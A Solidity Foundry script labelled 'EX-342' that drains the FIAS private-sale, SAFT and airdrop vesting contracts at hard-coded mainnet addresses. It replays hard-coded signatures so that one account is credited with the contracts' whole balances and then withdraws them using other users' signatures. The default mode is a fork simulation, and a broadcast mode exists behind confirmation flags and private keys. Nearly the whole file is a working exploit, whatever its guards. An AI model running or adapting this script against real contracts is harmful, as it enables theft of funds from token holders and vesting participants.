// SPDX-License-Identifier: MIT
pragma solidity ^0.8.25;

interface Vm {
    function envOr(string calldata, string calldata) external view returns (string memory);
    function envUint(string calldata) external view returns (uint256);
    function addr(uint256) external view returns (address);
    function startBroadcast(uint256) external;
    function stopBroadcast() external;
    function prank(address) external;
    function startPrank(address) external;
    function stopPrank() external;
    function deal(address, uint256) external;
}

interface IERC20 { function balanceOf(address) external view returns (uint256); }

interface IFiasVesting {
    struct Signer { address userAddress; address contractAddress; uint256 id; uint256 timestamp; bytes signature; }
    function addInvestorDetails(uint256 amount, Signer memory _signer) external;
    function withdrawTokenfunction(Signer memory _signer) external;
    function addAirdrop(uint256 airdropamount, Signer memory _signer) external;
    function withdrawAirdropfunction(Signer memory _signer) external;
    function getSigner(Signer memory _signer) external view returns (address);
    function signer() external view returns (address);
    function usedNonce(address user, uint256 timestamp) external view returns (bool);
    function isUserAdded(address user) external view returns (bool);
    function epoch() external view returns (uint256);
}

/// @notice EX-342 script. Default mode is a read-only fork simulation. A real
/// broadcast additionally requires an existing-investor key (INVESTOR_PRIVATE_KEY
/// for the historical ALICE address) plus a fresh helper key (PRIVATE_KEY), and
/// will still be economically negative (~$0.007 gross vs ~$0.15+ gas). Guarded:
/// no broadcast unless EXEC_MODE=broadcast + CONFIRM_BROADCAST=YES
/// + CONFIRM_INVESTOR_ROLE=YES + ACKNOWLEDGE_NEGATIVE_NET=YES.
contract FiasVestDrainScript {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant FIAS = 0x1d64231E179f074BAA3f22d44a6Ca3a2670b2709;
    address constant PRIV = 0x2e76e0B3bb0A71EC913e12a99e5B8CC2F71207Fd;
    address constant SAFT = 0x7A9ECcc3ED80bd0f028044e1fdEA05ee5655A4C8;
    address constant DROP = 0xC2A0dB4d8dd48db343CFe4Ae151AC975F5A08a75;
    address constant ALICE = 0x83A7cb0f21F68Aa0c8ae01EE7D404042F1d06608;
    address constant HELPER = address(0xB0B1);
    address constant SIGNER = 0xeee499c5691439cd88d0419EC216D1c4bAc942f7;

    event log_named_uint(string key, uint256 val);
    event log_named_address(string key, address val);

    function sigAlicePrivate() internal pure returns (IFiasVesting.Signer memory) {
        return IFiasVesting.Signer(ALICE, PRIV, 1, 1718119182408, hex"e51cb01d596e67094d1fad6b6536cbb7eeee2d116e7b3d664e09f24e23e57ed2710e6d0566c2cfe1c66f579819fc4c13a8d7fbd8e185db57dd55051333b06be71c");
    }
    function sigOtherPrivate() internal pure returns (IFiasVesting.Signer memory) {
        return IFiasVesting.Signer(0x6f54C4f9D906c3559F57DB4940B0327e91F56bC1, PRIV, 1, 1718170134885, hex"6687590552d1e74246639b7d9472efea013c198eeac7e6985c01cc8cb0ae01d7681cd9dbb297eaae695d858d97f914cd90c2e14078842d2e4400520fbeaff55c1b");
    }
    function sigAliceSaft() internal pure returns (IFiasVesting.Signer memory) {
        return IFiasVesting.Signer(ALICE, SAFT, 1, 1718120708956, hex"3e6625aec18156535a0cb52499fc8c677092c1c1c9732fee459e2584c3a0965026bf76fe8dceb5fb25cb4681b630eb02cbbb365d53b31e7aa051f16d704857321c");
    }
    function sigOtherSaft() internal pure returns (IFiasVesting.Signer memory) {
        return IFiasVesting.Signer(0x2d9940f1518AEae86eA66cb64D617f26d09F81A1, SAFT, 1, 1718120183946, hex"6603707806c4ea251417c5698e2068e3bb91157943ded6fa6feb910b283cef9e7743a23ea44f3b1a490c5bc88bd21e93e4abbe6fbbd0234768cb06785da4cd501c");
    }
    function sigAliceDrop() internal pure returns (IFiasVesting.Signer memory) {
        return IFiasVesting.Signer(ALICE, DROP, 1, 1718170855888, hex"85dc5b682ee931c81c87e3e9518e30c11081a7bb302d07ab9ab354b82e3d391801cf7877ec2d3035880486b58b54c495d4535a4baa23995067ab33d13902fc611c");
    }
    function sigOtherDrop() internal pure returns (IFiasVesting.Signer memory) {
        return IFiasVesting.Signer(0x742Ae95F13d68Cd6C8E7832573c65C8B7FE1617f, DROP, 1, 1718170119659, hex"9d0761b60546720e141a7470b2104179bd936dfff28da74ca3359ff563500616464b29120ae0b56eef19099a4b1ac9fb93343e711c2663785d00b1a57269a2311b");
    }

    function _addAll() internal {
        uint256 pBal = IERC20(FIAS).balanceOf(PRIV);
        uint256 sBal = IERC20(FIAS).balanceOf(SAFT);
        uint256 dBal = IERC20(FIAS).balanceOf(DROP);
        IFiasVesting(PRIV).addInvestorDetails(pBal * 100 / 117, sigAlicePrivate());
        IFiasVesting(SAFT).addInvestorDetails(sBal * 100 / 117, sigAliceSaft());
        IFiasVesting(DROP).addAirdrop(dBal, sigAliceDrop());
    }

    function _withdrawAll() internal {
        IFiasVesting(PRIV).withdrawTokenfunction(sigOtherPrivate());
        IFiasVesting(SAFT).withdrawTokenfunction(sigOtherSaft());
        IFiasVesting(DROP).withdrawAirdropfunction(sigOtherDrop());
    }

    function run() external {
        string memory execMode = vm.envOr("EXEC_MODE", string("dryrun"));
        if (keccak256(bytes(execMode)) == keccak256(bytes("broadcast"))) {
            require(keccak256(bytes(vm.envOr("CONFIRM_BROADCAST", string("NO")))) == keccak256(bytes("YES")), "CONFIRM_BROADCAST != YES");
            require(keccak256(bytes(vm.envOr("CONFIRM_INVESTOR_ROLE", string("NO")))) == keccak256(bytes("YES")), "CONFIRM_INVESTOR_ROLE != YES");
            require(keccak256(bytes(vm.envOr("ACKNOWLEDGE_NEGATIVE_NET", string("NO")))) == keccak256(bytes("YES")), "ACKNOWLEDGE_NEGATIVE_NET != YES");
            uint256 helperPk = vm.envUint("PRIVATE_KEY");
            uint256 investorPk = vm.envUint("INVESTOR_PRIVATE_KEY");
            address helper = vm.addr(helperPk);
            address investor = vm.addr(investorPk);
            require(investor == ALICE, "investor key must be historical ALICE");
            require(helper != investor, "helper must differ");
            require(IFiasVesting(PRIV).getSigner(sigAlicePrivate()) == SIGNER, "signer mismatch");
            require(!IFiasVesting(PRIV).isUserAdded(helper), "helper already added");
            require(!IFiasVesting(PRIV).usedNonce(helper, 1718119182408), "helper nonce used");
            require(!IFiasVesting(PRIV).usedNonce(investor, 1718170134885), "investor nonce used");
            require(IERC20(FIAS).balanceOf(PRIV) > 0 && IERC20(FIAS).balanceOf(SAFT) > 0 && IERC20(FIAS).balanceOf(DROP) > 0, "no balance");

            vm.startBroadcast(helperPk);
            _addAll();
            vm.stopBroadcast();

            vm.startBroadcast(investorPk);
            _withdrawAll();
            vm.stopBroadcast();
        } else {
            vm.deal(HELPER, 1 ether);
            vm.deal(ALICE, 1 ether);
            uint256 p0 = IERC20(FIAS).balanceOf(PRIV);
            uint256 s0 = IERC20(FIAS).balanceOf(SAFT);
            uint256 d0 = IERC20(FIAS).balanceOf(DROP);
            uint256 a0 = IERC20(FIAS).balanceOf(ALICE);
            emit log_named_uint("private_before", p0);
            emit log_named_uint("saft_before", s0);
            emit log_named_uint("drop_before", d0);
            vm.startPrank(HELPER);
            _addAll();
            vm.stopPrank();
            vm.startPrank(ALICE);
            _withdrawAll();
            vm.stopPrank();
            emit log_named_uint("private_after", IERC20(FIAS).balanceOf(PRIV));
            emit log_named_uint("saft_after", IERC20(FIAS).balanceOf(SAFT));
            emit log_named_uint("drop_after", IERC20(FIAS).balanceOf(DROP));
            emit log_named_uint("alice_gain", IERC20(FIAS).balanceOf(ALICE) - a0);
        }
    }
}
